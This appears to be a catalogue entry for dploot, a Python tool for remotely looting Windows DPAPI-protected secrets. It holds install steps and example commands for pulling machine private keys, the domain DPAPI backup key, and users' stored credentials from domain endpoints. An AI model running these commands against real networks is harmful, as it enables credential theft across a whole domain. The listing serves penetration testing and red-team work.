---
name: "dploot"
url: "https://github.com/zblurx/dploot"
tagline: "DPAPI looting remotely in Python"
order: 11
added: 2023-02-23
---

DPAPI (Data Protection Application Programming Interface) provides a set of APIs to encrypt and decrypt data where a user password is typically used to set the 'master key' (in a user scenario). So to leverage DPAPI to gain access to certain data (Chrome Cookies/Login Data, the Windows Credential Manager/Vault etc) we just need access to a password.

dploot is Python rewrite of SharpDPAPI written in C# by Harmj0y, which is itself a port of DPAPI from Mimikatz by gentilkiwi. It implements all the DPAPI logic of these tools, but this time it is usable with a python interpreter and from a Linux environment.

[Blog - Operational Guidance for Offensive User DPAPI Abuse](https://posts.specterops.io/operational-guidance-for-offensive-user-dpapi-abuse-1fb7fac8b107)

**Install: (Pip)** 

```bash
pip install dploot
```

**Install: (Git)** 

```bash
git clone https://github.com/zblurx/dploot.git
cd dploot
make
```

**Usage:** 

```bash
# Loot decrypted machine private key files as a Windows local administrator 
dploot machinecertificates -d waza.local -u Administrator -p 'Password!123' 192.168.56.14 -quiet

# Loot the DPAPI backup key as a Windows Domain Administrator (Will allow attacker to loot and decrypt any DPAPI protected password related to a domain user)
dploot backupkey -d waza.local -u Administrator -p 'Password!123' 192.168.56.112 -quiet

# Leverage the DPAPI backup key `key.pvk` to loot any user secrets stored on Windows domain joined endpoints
dploot certificates -d waza.local -u Administrator -p 'Password!123' 192.168.56.14 -pvk key.pvk  -quiet 
```
